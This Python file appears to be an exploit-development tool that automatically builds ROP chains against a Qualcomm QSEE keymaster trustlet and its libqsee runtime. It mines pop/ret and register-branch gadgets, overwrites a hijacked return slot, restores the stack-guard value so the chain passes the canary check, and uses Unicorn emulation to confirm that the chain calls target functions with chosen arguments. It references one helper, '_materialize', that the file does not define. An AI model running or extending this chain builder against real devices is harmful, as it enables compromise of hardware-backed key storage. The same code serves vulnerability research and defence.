import json, os, random, struct
from collections import deque
from unicorn import *
from unicorn.arm64_const import *
from libqsee_rt import LIB_BASE
from km_uc import BASE
from _q3paths import TW

KM_WORDS = {int(k): (v[1], v[2]) for k, v in json.load(open(os.path.join(TW, 'km_words.json'))).items()}
LQ_WORDS = {int(k): (v[1], v[2]) for k, v in json.load(open(os.path.join(TW, 'libqsee_words.json'))).items()}

SP_SIM = 0x70000000
ALLOWED_SIMPLE = {'nop', 'dsb', 'isb'}


def sim_ins(st, m, o):
    if m in ALLOWED_SIMPLE:
        return True
    if m in ('ldr', 'ldp'):
        if '[' not in o or ']' not in o:
            return False
        dst_part, rest = o.split('[', 1)
        raw_dsts = [d.strip() for d in dst_part.strip().rstrip(',').split(',')]
        inside = rest.split(']')[0]
        after = o[o.index(']') + 1:].strip()
        if '!' in after:
            return False
        parts = [p.strip() for p in inside.split(',')]
        bname = parts[0]
        if bname != 'sp' and not (bname.startswith('x') and bname[1:].isdigit()):
            return False
        off = 0
        if len(parts) > 1:
            if not parts[1].startswith('#'):
                return False
            try:
                off = int(parts[1][1:], 0)
            except ValueError:
                return False
        bv = st.get(bname)
        if not isinstance(bv, int):
            return False
        addr = bv + off
        cur = addr
        for d in raw_dsts:
            if d.startswith('x') and d[1:].isdigit():
                st[d] = ('SLOT', cur)
                cur += 8
            elif d.startswith('w') and d[1:].isdigit():
                st['x' + d[1:]] = ('SLOT32', cur)
                cur += 4
            else:
                return False
        if after.startswith(', #'):
            try:
                imm = int(after.split('#')[1], 0)
            except ValueError:
                return False
            st[bname] = bv + imm
        elif after != '':
            return False
        return True
    if m == 'mov':
        parts = [p.strip() for p in o.split(',')]
        if len(parts) != 2:
            return False
        d, s = parts
        if not (d.startswith('x') and d[1:].isdigit()) and not (d.startswith('w') and d[1:].isdigit()):
            return False
        dn = 'x' + d[1:]
        if s.startswith('#'):
            try:
                v = int(s[1:], 0)
            except ValueError:
                return False
            st[dn] = v & (0xffffffff if d.startswith('w') else 0xffffffffffffffff)
            return True
        if s in ('xzr', 'wzr'):
            st[dn] = 0
            return True
        if s.startswith('x') and s[1:].isdigit() and d.startswith('x'):
            st[dn] = st[s]
            return True
        return False
    if m in ('add', 'sub'):
        parts = [p.strip() for p in o.split(',')]
        if len(parts) != 3:
            return False
        d, s1, s2 = parts
        if not s2.startswith('#'):
            return False
        try:
            imm = int(s2[1:], 0) * (1 if m == 'add' else -1)
        except ValueError:
            return False
        dn = 'sp' if d == 'sp' else ('x' + d[1:] if d.startswith('x') else None)
        s1n = 'sp' if s1 == 'sp' else ('x' + s1[1:] if s1.startswith('x') else None)
        if dn is None or s1n is None:
            return False
        bv = st[s1n]
        if not isinstance(bv, int):
            return False
        st[dn] = bv + imm
        return True
    return False


def is_branch_or_store(m):
    if m in ('b', 'bl', 'br', 'blr', 'ret', 'udf', 'svc') or m.startswith('b.') or m in ('cbz', 'cbnz', 'tbz', 'tbnz'):
        return True
    if m.startswith('st'):
        return True
    return False


def _slot_off_ok(a, align=8):
    off = a - SP_SIM
    return 0 <= off <= 0x600 and off % align == 0


def extract_pop_gadgets(words, mod):
    pops = []
    for a in sorted(words):
        if words[a][0] != 'ret':
            continue
        for back in range(2, 11):
            st_a = a - 4 * (back - 1)
            st = {f'x{r}': ('INREG', r) for r in range(31)}
            st['sp'] = SP_SIM
            seq = []
            ok = True
            for k in range(back - 1):
                pc = st_a + 4 * k
                if pc not in words:
                    ok = False
                    break
                m, o = words[pc]
                if is_branch_or_store(m) or not sim_ins(st, m, o):
                    ok = False
                    break
                seq.append(f'{m} {o}')
            if not ok:
                continue
            x30v = st.get('x30')
            spv = st['sp']
            if not (isinstance(x30v, tuple) and x30v[0] == 'SLOT' and isinstance(spv, int)):
                continue
            sp_delta = spv - SP_SIM
            if not (16 <= sp_delta <= 0x400 and sp_delta % 16 == 0):
                continue
            if not _slot_off_ok(x30v[1], 8):
                continue
            x30_off = x30v[1] - SP_SIM
            reg_loads = {}
            slot_ok = True
            for r in range(31):
                v = st[f'x{r}']
                if isinstance(v, tuple) and v[0] == 'SLOT':
                    if not _slot_off_ok(v[1], 8):
                        slot_ok = False
                        break
                    reg_loads[r] = v[1] - SP_SIM
            if not slot_ok:
                continue
            pops.append({
                'kind': 'POP', 'mod': mod, 'start': st_a,
                'sp_delta': sp_delta, 'x30_off': x30_off,
                'reg_loads': reg_loads,
                'touches_x0': st['x0'] != ('INREG', 0),
                'seq': ' ; '.join(seq) + ' ; ret',
            })
    uniq = {}
    for g in pops:
        uniq[(g['mod'], g['start'], g['sp_delta'], g['x30_off'], tuple(sorted(g['reg_loads'].items())))] = g
    return list(uniq.values())


def extract_call_br_gadgets(words, mod):
    cbs = []
    for a in sorted(words):
        m, o = words[a]
        if m != 'br':
            continue
        treg = o.strip()
        if treg in ('x30', 'x29') or not (treg.startswith('x') and treg[1:].isdigit()):
            continue
        for back in range(1, 25):
            st_a = a - 4 * (back - 1)
            st = {f'x{r}': ('INREG', r) for r in range(31)}
            st['sp'] = SP_SIM
            seq = []
            ok = True
            for k in range(back - 1):
                pc = st_a + 4 * k
                if pc not in words:
                    ok = False
                    break
                mm, oo = words[pc]
                if is_branch_or_store(mm) or not sim_ins(st, mm, oo):
                    ok = False
                    break
                seq.append(f'{mm} {oo}')
            if not ok:
                continue
            spv = st['sp']
            x30v = st['x30']
            if not (isinstance(spv, int) and isinstance(x30v, tuple) and x30v[0] == 'SLOT'):
                continue
            sp_br_delta = spv - SP_SIM
            if not (16 <= sp_br_delta <= 0x600 and sp_br_delta % 16 == 0):
                continue
            if not _slot_off_ok(x30v[1], 8):
                continue
            x30_off = x30v[1] - SP_SIM

            def norm_src(v):
                if isinstance(v, int):
                    return ('IMM', v)
                if isinstance(v, tuple) and v[0] == 'SLOT' and _slot_off_ok(v[1], 8):
                    return ('SLOT', v[1] - SP_SIM)
                if isinstance(v, tuple) and v[0] == 'SLOT32' and _slot_off_ok(v[1], 4):
                    return ('SLOT32', v[1] - SP_SIM)
                if isinstance(v, tuple) and v[0] == 'INREG':
                    return ('REG', v[1])
                return None

            s_fn = norm_src(st[treg])
            s_x0 = norm_src(st['x0'])
            s_x1 = norm_src(st['x1'])
            s_x2 = norm_src(st['x2'])
            if s_fn is None or s_x0 is None or s_x1 is None or s_x2 is None:
                continue
            if s_fn[0] == 'IMM':
                continue
            cbs.append({
                'kind': 'CALL_BR', 'mod': mod, 'start': st_a, 'treg': treg,
                'fn_src': s_fn, 'args_src': (s_x0, s_x1, s_x2),
                'x30_off': x30_off, 'sp_delta': sp_br_delta,
                'seq': ' ; '.join(seq) + ' ; br ' + treg,
            })
    uniq = {}
    for g in cbs:
        uniq[(g['mod'], g['start'], g['treg'], str(g['fn_src']), str(g['args_src']), g['x30_off'], g['sp_delta'])] = g
    return list(uniq.values())


def gadget_abs(g, base_km=None, base_lq=None):
    bk = BASE if base_km is None else base_km
    bl = LIB_BASE if base_lq is None else base_lq
    return (bk + g['start']) if g['mod'] == 'km' else (bl + g['start'])


def resolve_fn_spec(fn_spec, base_km, base_lq):
    if isinstance(fn_spec, tuple):
        return (base_km if fn_spec[0] == 'km' else base_lq) + fn_spec[1]
    return fn_spec


class RopCompiler:
    def __init__(self, km):
        self.km = km
        self.uc = km.uc
        self.pops = extract_pop_gadgets(KM_WORDS, 'km') + extract_pop_gadgets(LQ_WORDS, 'lq')
        self.cbs = extract_call_br_gadgets(KM_WORDS, 'km') + extract_call_br_gadgets(LQ_WORDS, 'lq')
        self.pops_keep_x0 = [p for p in self.pops if not p['touches_x0']]
        self.pop_reg_map = {}
        for p in self.pops:
            for r in p['reg_loads']:
                if r in (30,):
                    continue
                self.pop_reg_map.setdefault(r, []).append(p)
        self.pop_settable_regs = set(self.pop_reg_map.keys()) - {29}

    def _materialize_multi(self, order, roles, entry_sp, final_sp, final_pc, hijack_slot, orig_words, win_lo, win_hi, forbidden_qwords, final_regs, base_km=None, base_lq=None):
        w = {}
        bk = BASE if base_km is None else base_km
        bl = LIB_BASE if base_lq is None else base_lq

        def put32(addr, val):
            val &= 0xffffffff
            if addr < win_lo or addr + 4 > win_hi:
                return False
            for fq in forbidden_qwords:
                if addr == fq or addr == fq + 4:
                    return False
            if addr in w and w[addr] != val:
                return False
            w[addr] = val
            return True

        sp = entry_sp
        n = len(order)
        for idx, g in enumerate(order):
            next_pc = gadget_abs(order[idx + 1], bk, bl) if idx + 1 < n else final_pc
            xs = sp + g['x30_off']
            if xs % 8 != 0 or not (put32(xs, next_pc & 0xffffffff) and put32(xs + 4, (next_pc >> 32) & 0xffffffff)):
                return None
            role = roles[idx]
            rtype = role[0]
            if rtype == 'cb':
                fn_spec, fargs = role[1]
                fn_val = resolve_fn_spec(fn_spec, bk, bl)
                desired = [fn_val, fargs[0], fargs[1], fargs[2]]
                for s, dv in zip((g['fn_src'],) + g['args_src'], desired):
                    if s[0] == 'IMM':
                        if (s[1] & 0xffffffffffffffff) != (dv & 0xffffffffffffffff):
                            return None
                    elif s[0] == 'SLOT':
                        ad = sp + s[1]
                        if ad % 8 != 0 or not (put32(ad, dv & 0xffffffff) and put32(ad + 4, (dv >> 32) & 0xffffffff)):
                            return None
                    elif s[0] == 'SLOT32':
                        ad = sp + s[1]
                        if ad % 4 != 0 or not put32(ad, dv & 0xffffffff):
                            return None
            elif rtype == 'pre':
                reg_req = role[1]
                for r, dv in reg_req.items():
                    if r in g['reg_loads']:
                        ad = sp + g['reg_loads'][r]
                        if ad % 8 != 0 or not (put32(ad, dv & 0xffffffff) and put32(ad + 4, (dv >> 32) & 0xffffffff)):
                            return None
            elif rtype == 'tail':
                for r, dv in final_regs.items():
                    if r in g['reg_loads']:
                        ad = sp + g['reg_loads'][r]
                        if ad % 8 != 0 or not (put32(ad, dv & 0xffffffff) and put32(ad + 4, (dv >> 32) & 0xffffffff)):
                            return None
            sp += g['sp_delta']
        if sp != final_sp:
            return None
        first_pc = gadget_abs(order[0], bk, bl)
        if not (put32(hijack_slot, first_pc & 0xffffffff) and put32(hijack_slot + 4, (first_pc >> 32) & 0xffffffff)):
            return None
        min_a = min(w.keys()) & ~3
        max_a = max(w.keys())
        words = []
        cur = min_a
        while cur <= max_a:
            words.append(w.get(cur, orig_words.get(cur, 0)))
            cur += 4
        return {'words': words, 'min_addr': min_a, 'max_addr': cur, 'w': w, 'order': order}

    def build_verified_calls(self, calls, entry_sp, hijack_slot, final_sp, real_final_pc, win_lo, win_hi, orig_words, final_regs=None, forbidden_qwords=(), rsp_check_ptr=None, rsp_desc_addr=0x31001000, stop_addr=0x62008000, seed=1234, max_attempts=3000, target_bases=None, probe_bases=None):
        from unicorn import UC_PROT_ALL, UcError
        rng = random.Random(seed)
        final_regs = dict(final_regs or {})
        forbidden_qwords = set(forbidden_qwords)
        pk_km, pk_lq = probe_bases if probe_bases is not None else (BASE, LIB_BASE)
        tb_km, tb_lq = target_bases if target_bases is not None else (pk_km, pk_lq)

        per_call_cands = []
        for fn_spec, args in calls:
            probe_fn = resolve_fn_spec(fn_spec, pk_km, pk_lq)
            desired_probe = [probe_fn, args[0], args[1], args[2]]
            cc = []
            for cb in self.cbs:
                ok = True
                reg_req_t = {}
                for s, dv in zip((cb['fn_src'],) + cb['args_src'], desired_probe):
                    if s[0] == 'IMM':
                        if (s[1] & 0xffffffffffffffff) != (dv & 0xffffffffffffffff):
                            ok = False
                            break
                    elif s[0] == 'REG':
                        r = s[1]
                        if r not in self.pop_settable_regs:
                            ok = False
                            break
                        if r in reg_req_t and reg_req_t[r] != dv:
                            ok = False
                            break
                        reg_req_t[r] = dv
                if ok:
                    cc.append((cb, reg_req_t))
            cc_compact = [x for x in cc if x[0]['sp_delta'] <= 0x100]
            if cc_compact:
                cc = cc_compact
            if not cc:
                raise RuntimeError(f'No pop-satisfiable CALL_BR candidates for fn_spec={fn_spec} args={[hex(a) for a in args]}')
            per_call_cands.append(cc)

        def ensure_mapped(lo, hi):
            pg = lo & ~0xfff
            end = (hi + 0xfff) & ~0xfff
            while pg < end:
                try:
                    self.uc.mem_map(pg, 0x1000, UC_PROT_ALL)
                except UcError:
                    pass
                pg += 0x1000

        save_lo = (win_lo - 0x100) & ~0x3
        save_hi = win_hi + 0x100
        ensure_mapped(save_lo, save_hi)
        orig_mem = bytes(self.uc.mem_read(save_lo, save_hi - save_lo))
        saved_fault = self.km.fault_info
        stats = {'mat_none': 0, 'exc': 0, 'fault': 0, 'pc': 0, 'hits': 0, 'args': 0, 'tail': 0, 'rsp': 0, 'pops': 0, 'sp_ovf': 0}
        fn_hits = []

        if rsp_check_ptr is not None:
            ensure_mapped(rsp_check_ptr, rsp_check_ptr + 64)
            rsp_save = bytes(self.uc.mem_read(rsp_check_ptr, 64))
        else:
            rsp_save = None
        ensure_mapped(rsp_desc_addr, rsp_desc_addr + 32)
        rsp_desc_save = bytes(self.uc.mem_read(rsp_desc_addr, 16))
        guard_slot = (final_regs.get(29, 0) - 8) & 0xffffffffffffffff if final_regs.get(29) else 0
        guard_ptr_p = struct.unpack('<Q', bytes(self.uc.mem_read(pk_km + 0x532f8, 8)))[0]
        guard_val_p = struct.unpack('<Q', bytes(self.uc.mem_read(guard_ptr_p, 8)))[0]

        def hk_fn(target_va, uc):
            fn_hits.append((target_va, uc.reg_read(UC_ARM64_REG_X0), uc.reg_read(UC_ARM64_REG_X1), uc.reg_read(UC_ARM64_REG_X2)))

        unique_probe_fns = sorted(set(resolve_fn_spec(fn_spec, pk_km, pk_lq) for fn_spec, _ in calls))
        handles_fn = []
        for fv in unique_probe_fns:
            def make_hk(target_va):
                def _h(uc, addr, size, u):
                    hk_fn(target_va, uc)
                    uc.reg_write(UC_ARM64_REG_X0, 0)
                    uc.reg_write(UC_ARM64_REG_PC, uc.reg_read(UC_ARM64_REG_X30))
                return _h
            handles_fn.append(self.uc.hook_add(UC_HOOK_CODE, make_hk(fv), None, fv, fv))
            self.uc.ctl_flush_tb()

        final_pc_probe = (pk_km + (real_final_pc - BASE)) if isinstance(real_final_pc, int) else real_final_pc
        final_pc_target = (tb_km + (real_final_pc - BASE)) if isinstance(real_final_pc, int) else real_final_pc

        try:
            for att in range(max_attempts):
                order = []
                roles = []
                sp_sim = entry_sp
                fail = False
                for ci, (fn_spec, args) in enumerate(calls):
                    cb, reg_req = per_call_cands[ci][rng.randrange(len(per_call_cands[ci]))]
                    remaining = set(reg_req.keys())
                    for _step in range(12):
                        if not remaining:
                            break
                        cand_pool = []
                        for r in remaining:
                            cand_pool.extend(self.pop_reg_map.get(r, []))
                        if not cand_pool:
                            break
                        sample = [cand_pool[rng.randrange(len(cand_pool))] for _ in range(min(40, len(cand_pool)))]
                        p = max(sample, key=lambda pp: (len(set(pp['reg_loads'].keys()) & remaining), -pp['sp_delta']))
                        order.append(p)
                        roles.append(('pre', reg_req))
                        remaining -= set(p['reg_loads'].keys())
                        sp_sim += p['sp_delta']
                    if remaining:
                        stats['pops'] += 1
                        fail = True
                        break
                    order.append(cb)
                    roles.append(('cb', (fn_spec, args)))
                    sp_sim += cb['sp_delta']
                    if sp_sim >= final_sp:
                        stats['sp_ovf'] += 1
                        fail = True
                        break
                if fail:
                    continue
                tail = self._tail_for_regs(sp_sim, final_sp, set(final_regs.keys()), rng)
                if tail is None:
                    stats['tail'] += 1
                    continue
                for tp in tail:
                    order.append(tp)
                    roles.append(('tail',))
                mat_p = self._materialize_multi(order, roles, entry_sp, final_sp, final_pc_probe, hijack_slot, orig_words, win_lo, win_hi, forbidden_qwords, final_regs, base_km=pk_km, base_lq=pk_lq)
                if mat_p is None:
                    stats['mat_none'] += 1
                    continue

                self.uc.mem_write(mat_p['min_addr'], b''.join(struct.pack('<I', w) for w in mat_p['words']))
                if guard_slot:
                    self.uc.mem_write(guard_slot, struct.pack('<Q', guard_val_p))
                self.uc.mem_write(final_sp + 0x28, struct.pack('<Q', stop_addr))
                if rsp_check_ptr is not None:
                    self.uc.mem_write(rsp_check_ptr, b'\x55' * 32)
                    self.uc.mem_write(rsp_desc_addr, struct.pack('<QQ', rsp_check_ptr, 0x7ff8))
                fn_hits.clear()
                self.km.fault_info = None
                first_pc = mat_p['w'][hijack_slot] | (mat_p['w'][hijack_slot + 4] << 32)
                self.uc.reg_write(UC_ARM64_REG_SP, entry_sp)
                self.uc.reg_write(UC_ARM64_REG_X29, orig_words.get(entry_sp, 0) | (orig_words.get(entry_sp + 4, 0) << 32))
                self.uc.reg_write(UC_ARM64_REG_X30, first_pc)
                self.uc.reg_write(UC_ARM64_REG_TPIDRRO_EL0, 0x66000000)
                ok_run = True
                try:
                    self.uc.emu_start(first_pc, stop_addr, count=100000, timeout=500_000)
                except UcError:
                    ok_run = False
                pc_now = self.uc.reg_read(UC_ARM64_REG_PC)
                st_hdr = None
                if rsp_check_ptr is not None:
                    st_hdr = struct.unpack('<I', bytes(self.uc.mem_read(rsp_check_ptr, 4)))[0]
                self.uc.mem_write(save_lo, orig_mem)
                if rsp_save is not None:
                    self.uc.mem_write(rsp_check_ptr, rsp_save)
                self.uc.mem_write(rsp_desc_addr, rsp_desc_save)
                if not ok_run:
                    stats['exc'] += 1
                    continue
                if self.km.fault_info is not None:
                    stats['fault'] += 1
                    continue
                if pc_now != stop_addr:
                    stats['pc'] += 1
                    continue
                if len(fn_hits) != len(calls):
                    stats['hits'] += 1
                    continue
                args_ok = True
                for hit, (fn_spec, exp_args) in zip(fn_hits, calls):
                    exp_fn = resolve_fn_spec(fn_spec, pk_km, pk_lq)
                    if hit[0] != exp_fn or hit[1] != (exp_args[0] & 0xffffffffffffffff) or hit[2] != (exp_args[1] & 0xffffffffffffffff) or hit[3] != (exp_args[2] & 0xffffffffffffffff):
                        args_ok = False
                        break
                if not args_ok:
                    stats['args'] += 1
                    continue
                if rsp_check_ptr is not None and st_hdr != 0:
                    stats['rsp'] += 1
                    continue

                mat_final = self._materialize_multi(order, roles, entry_sp, final_sp, final_pc_target, hijack_slot, orig_words, win_lo, win_hi, forbidden_qwords, final_regs, base_km=tb_km, base_lq=tb_lq)
                if mat_final is None or mat_final['min_addr'] != mat_p['min_addr'] or len(mat_final['words']) != len(mat_p['words']):
                    stats['mat_none'] += 1
                    continue
                mat_final['summary'] = [(g['mod'], hex(g['start']), g['kind'], hex(entry_sp + sum(x['sp_delta'] for x in order[:i])), hex(g['sp_delta'])) for i, g in enumerate(order)]
                mat_final['attempts_used'] = att + 1
                return mat_final
        finally:
            for h in handles_fn:
                self.uc.hook_del(h)
            self.uc.mem_write(save_lo, orig_mem)
            if rsp_save is not None:
                self.uc.mem_write(rsp_check_ptr, rsp_save)
            self.uc.mem_write(rsp_desc_addr, rsp_desc_save)
            self.km.fault_info = saved_fault
        raise RuntimeError(f'No verified multi-call chain found after {max_attempts} attempts (stats={stats})')

    def _tail_for_regs(self, start_sp, target_sp, need_regs, rng):
        if not hasattr(self, '_tail_cache'):
            self._tail_cache = {}
        if not hasattr(self, '_delta_groups'):
            dg = {}
            for p in self.pops:
                sd = p['sp_delta']
                if sd <= 0 or sd % 16 != 0:
                    continue
                lst = dg.setdefault(sd, [])
                if len(lst) < 10 and all(x['x30_off'] != p['x30_off'] for x in lst):
                    lst.append(p)
            self._delta_groups = dg
        dg = self._delta_groups
        if not dg:
            return None

        ckey = (start_sp, target_sp, tuple(sorted(need_regs)))
        entry = self._tail_cache.get(ckey)
        if entry is None:
            need_set = set(need_regs)
            rem_total = target_sp - start_sp
            if rem_total < 0:
                self._tail_cache[ckey] = (None, None, None, [], 0)
                return None
            coins_u = sorted((sd // 16 for sd in dg.keys()), reverse=True)
            max_u = rem_total // 16
            dp_ok = [False] * (max_u + 1)
            dp_prev = [-1] * (max_u + 1)
            dp_coin = [0] * (max_u + 1)
            dp_ok[0] = True
            for u in range(1, max_u + 1):
                for c in coins_u:
                    if c <= u and dp_ok[u - c]:
                        dp_ok[u] = True
                        dp_prev[u] = u - c
                        dp_coin[u] = c * 16
                        break

            covers = {}
            all_pool = self.pops
            if not need_set:
                covers[()] = ()
            else:
                for p in all_pool:
                    if len(set(p['reg_loads'].keys()) & need_set) == len(need_set):
                        covers[(p['start'], p['sp_delta'])] = (p,)
                # deterministic sample over stride positions for diverse greedy covers
                for seed_i in range(400):
                    seq = []
                    rem = set(need_set)
                    for _step in range(3):
                        if not rem:
                            break
                        # pseudo-random deterministic stride sample
                        st_idx = (seed_i * 7919 + _step * 104729) % len(all_pool)
                        cand = []
                        for k in range(24):
                            cand.append(all_pool[(st_idx + k * 131) % len(all_pool)])
                        cand = [p for p in cand if set(p['reg_loads'].keys()) & rem]
                        if not cand:
                            break
                        p = max(cand, key=lambda pp: len(set(pp['reg_loads'].keys()) & rem))
                        seq.append(p)
                        rem -= set(p['reg_loads'].keys()) & need_set
                    if not rem and seq:
                        key = tuple((g['start'], g['sp_delta']) for g in seq)
                        covers[key] = tuple(seq)
            cov_list = sorted(covers.values(), key=lambda s: (len(s), sum(g['sp_delta'] for g in s)))
            entry = (dp_ok, dp_prev, dp_coin, cov_list, 0)
            self._tail_cache[ckey] = entry

        dp_ok, dp_prev, dp_coin, cov_list, idx = entry
        if not cov_list and need_regs:
            return None
        max_u = len(dp_ok) - 1
        # Cycle through cover candidates deterministically across calls
        n_cov = max(1, len(cov_list))
        for off in range(min(n_cov, 40)):
            cov = cov_list[(idx + off) % n_cov] if cov_list else ()
            used_sp = sum(g['sp_delta'] for g in cov)
            rem = target_sp - start_sp - used_sp
            if rem < 0:
                continue
            rem_u = rem // 16
            if rem_u > max_u or not dp_ok[rem_u]:
                continue
            deltas = []
            u = rem_u
            while u > 0:
                d = dp_coin[u]
                deltas.append(d)
                u = dp_prev[u]
            fillers = [dg[d][(idx + i) % len(dg[d])] for i, d in enumerate(deltas)]
            self._tail_cache[ckey] = (dp_ok, dp_prev, dp_coin, cov_list, idx + 1)
            return fillers + list(cov)
        self._tail_cache[ckey] = (dp_ok, dp_prev, dp_coin, cov_list, idx + 1)
        return None

    def build_verified_single_call(self, fn_val, args, entry_sp, hijack_slot, final_sp, real_final_pc, win_lo, win_hi, orig_words, final_regs=None, forbidden_qwords=(), rsp_check_ptr=None, rsp_desc_addr=0x31001000, stop_addr=0x62008000, seed=1234, max_attempts=1500):
        rng = random.Random(seed)
        final_regs = dict(final_regs or {})
        forbidden_qwords = set(forbidden_qwords)
        desired = [fn_val, args[0], args[1], args[2]]

        cand_cbs = []
        for cb in self.cbs:
            ok = True
            reg_req_t = {}
            for s, dv in zip((cb['fn_src'],) + cb['args_src'], desired):
                if s[0] == 'IMM':
                    if (s[1] & 0xffffffffffffffff) != (dv & 0xffffffffffffffff):
                        ok = False
                        break
                elif s[0] == 'REG':
                    r = s[1]
                    if r not in self.pop_settable_regs:
                        ok = False
                        break
                    if r in reg_req_t and reg_req_t[r] != dv:
                        ok = False
                        break
                    reg_req_t[r] = dv
            if ok:
                cand_cbs.append((cb, reg_req_t))
        if not cand_cbs:
            raise RuntimeError('No pop-satisfiable CALL_BR candidates for this target/args')

        save_lo = win_lo - 0x4000
        save_hi = win_hi + 0x4000
        orig_mem = bytes(self.uc.mem_read(save_lo, save_hi - save_lo))
        saved_fault = self.km.fault_info
        stats = {'mat_none': 0, 'exc': 0, 'fault': 0, 'pc': 0, 'hits': 0, 'args': 0, 'tail': 0, 'rsp': 0, 'pops': 0}
        fn_hits = []
        rsp_desc_save = bytes(self.uc.mem_read(rsp_desc_addr, 16)) if rsp_check_ptr is not None else None

        def hk_fn(uc, addr, size, u):
            fn_hits.append((uc.reg_read(UC_ARM64_REG_X0), uc.reg_read(UC_ARM64_REG_X1), uc.reg_read(UC_ARM64_REG_X2), uc.reg_read(UC_ARM64_REG_SP)))
            uc.reg_write(UC_ARM64_REG_X0, 0)
            uc.reg_write(UC_ARM64_REG_PC, uc.reg_read(UC_ARM64_REG_X30))

        h_fn = self.uc.hook_add(UC_HOOK_CODE, hk_fn, None, fn_val, fn_val)
        try:
            for att in range(max_attempts):
                cb, reg_req = cand_cbs[att % len(cand_cbs)] if att < len(cand_cbs) * 3 else rng.choice(cand_cbs)
                # randomize within group after first pass
                if att >= len(cand_cbs) * 3:
                    cb, reg_req = rng.choice(cand_cbs)

                order = []
                remaining = set(reg_req.keys())
                sp_sim = entry_sp
                fail_pops = False
                for _step in range(12):
                    if not remaining:
                        break
                    cand_pool = []
                    for r in remaining:
                        cand_pool.extend(self.pop_reg_map.get(r, []))
                    if not cand_pool:
                        break
                    p = cand_pool[rng.randrange(len(cand_pool))]
                    order.append(p)
                    remaining -= set(p['reg_loads'].keys())
                    sp_sim += p['sp_delta']
                if remaining:
                    stats['pops'] += 1
                    continue

                idx_cb = len(order)
                order.append(cb)
                sp_after_cb = sp_sim + cb['sp_delta']
                if sp_after_cb > final_sp:
                    continue
                tail = self._tail_for_regs(sp_after_cb, final_sp, set(final_regs.keys()), rng)
                if tail is None:
                    stats['tail'] += 1
                    continue
                order += tail
                mat = self._materialize(order, idx_cb, entry_sp, final_sp, real_final_pc, desired, reg_req, final_regs, hijack_slot, orig_words, win_lo, win_hi, forbidden_qwords)
                if mat is None:
                    stats['mat_none'] += 1
                    continue

                self.uc.mem_write(mat['min_addr'], b''.join(struct.pack('<I', w) for w in mat['words']))
                if rsp_check_ptr is not None:
                    self.uc.mem_write(rsp_check_ptr, b'\x55' * 32)
                    self.uc.mem_write(rsp_desc_addr, struct.pack('<QQ', rsp_check_ptr, 0x7ff8))
                fn_hits.clear()
                self.km.fault_info = None
                first_pc = mat['w'][hijack_slot] | (mat['w'][hijack_slot + 4] << 32)
                self.uc.reg_write(UC_ARM64_REG_SP, entry_sp)
                self.uc.reg_write(UC_ARM64_REG_X29, orig_words.get(entry_sp, 0) | (orig_words.get(entry_sp + 4, 0) << 32))
                self.uc.reg_write(UC_ARM64_REG_X30, first_pc)
                self.uc.reg_write(UC_ARM64_REG_TPIDRRO_EL0, 0x66000000)
                ok_run = True
                try:
                    self.uc.emu_start(first_pc, stop_addr, count=50000, timeout=10_000_000)
                except UcError:
                    ok_run = False
                pc_now = self.uc.reg_read(UC_ARM64_REG_PC)
                st_hdr = None
                if rsp_check_ptr is not None:
                    st_hdr = struct.unpack('<I', bytes(self.uc.mem_read(rsp_check_ptr, 4)))[0]
                self.uc.mem_write(save_lo, orig_mem)
                if rsp_desc_save is not None:
                    self.uc.mem_write(rsp_desc_addr, rsp_desc_save)
                if not ok_run:
                    stats['exc'] += 1
                    continue
                if self.km.fault_info is not None:
                    stats['fault'] += 1
                    continue
                if pc_now != stop_addr:
                    stats['pc'] += 1
                    continue
                if len(fn_hits) != 1:
                    stats['hits'] += 1
                    continue
                px0, px1, px2, psp = fn_hits[0]
                if px0 != (args[0] & 0xffffffffffffffff) or px1 != (args[1] & 0xffffffffffffffff) or px2 != (args[2] & 0xffffffffffffffff):
                    stats['args'] += 1
                    continue
                if rsp_check_ptr is not None and st_hdr != 0:
                    stats['rsp'] += 1
                    continue
                mat['summary'] = [(g['mod'], hex(g['start']), g['kind'], hex(entry_sp + sum(x['sp_delta'] for x in order[:i])), hex(g['sp_delta'])) for i, g in enumerate(order)]
                mat['attempts_used'] = att + 1
                return mat
        finally:
            self.uc.hook_del(h_fn)
            self.uc.mem_write(save_lo, orig_mem)
            if rsp_desc_save is not None:
                self.uc.mem_write(rsp_desc_addr, rsp_desc_save)
            self.km.fault_info = saved_fault
        raise RuntimeError(f'No verified chain found after {max_attempts} attempts (cand_cbs={len(cand_cbs)}, stats={stats})')
